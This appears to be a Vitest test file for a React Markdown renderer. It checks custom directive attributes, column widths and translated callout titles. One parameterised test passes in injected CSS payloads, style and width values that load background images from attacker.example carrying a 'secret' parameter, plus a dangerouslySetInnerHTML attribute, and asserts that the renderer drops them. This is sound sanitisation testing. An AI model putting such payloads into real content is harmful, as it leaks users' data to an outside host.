// @vitest-environment jsdom

import { act, cleanup, render } from '@testing-library/react';
import { i18nInstance } from '@vertesia/ui/i18n';
import { afterEach, describe, expect, it } from 'vitest';
import { MarkdownRenderer } from './MarkdownRenderer.js';

afterEach(cleanup);

function renderDirective(opening: string) {
    const { container } = render(<MarkdownRenderer>{`${opening}\nhello\n:::`}</MarkdownRenderer>);
    return container.querySelector<HTMLElement>('.md-content [class^="md-"]');
}

describe('directive attributes', () => {
    it('keeps the id and class of a custom container', () => {
        const element = renderDirective(':::card{#intro .wide}');
        expect(element?.id).toBe('intro');
        expect(element?.className).toBe('md-card wide');
    });

    it.each([
        ':::card{style="background-image:url(https://attacker.example/a.png?d=secret)"}',
        ':::card{dangerouslySetInnerHTML="x"}',
        ':::column{width="1px;background-image:url(https://attacker.example/a.png?d=secret)"}',
        ':::column{width="url(https://attacker.example/a.png)"}',
    ])('drops what could load content or break rendering: %s', (opening) => {
        const element = renderDirective(opening);
        expect(element?.textContent).toContain('hello');
        expect(element?.getAttribute('style')).toBeNull();
    });

    it.each(['50%', '12.5rem', '200px'])('sizes a column to %s', (width) => {
        expect(renderDirective(`:::column{width=${width}}`)?.style.flexBasis).toBe(width);
    });
});

describe('callout titles', () => {
    afterEach(() => act(() => i18nInstance.changeLanguage('en')));

    it('follow the language, for a directive and for a GitHub alert', async () => {
        const { container } = render(
            <MarkdownRenderer>{':::warning\nhello\n:::\n\n> [!NOTE]\n> hello'}</MarkdownRenderer>,
        );
        const titles = () =>
            Array.from(
                container.querySelectorAll('.md-callout-title, .markdown-alert-title'),
                (title) => title.textContent,
            );
        expect(titles()).toEqual(['Warning', 'NOTE']);

        await act(() => i18nInstance.changeLanguage('fr'));
        expect(titles()).toEqual(['Avertissement', 'REMARQUE']);
    });
});
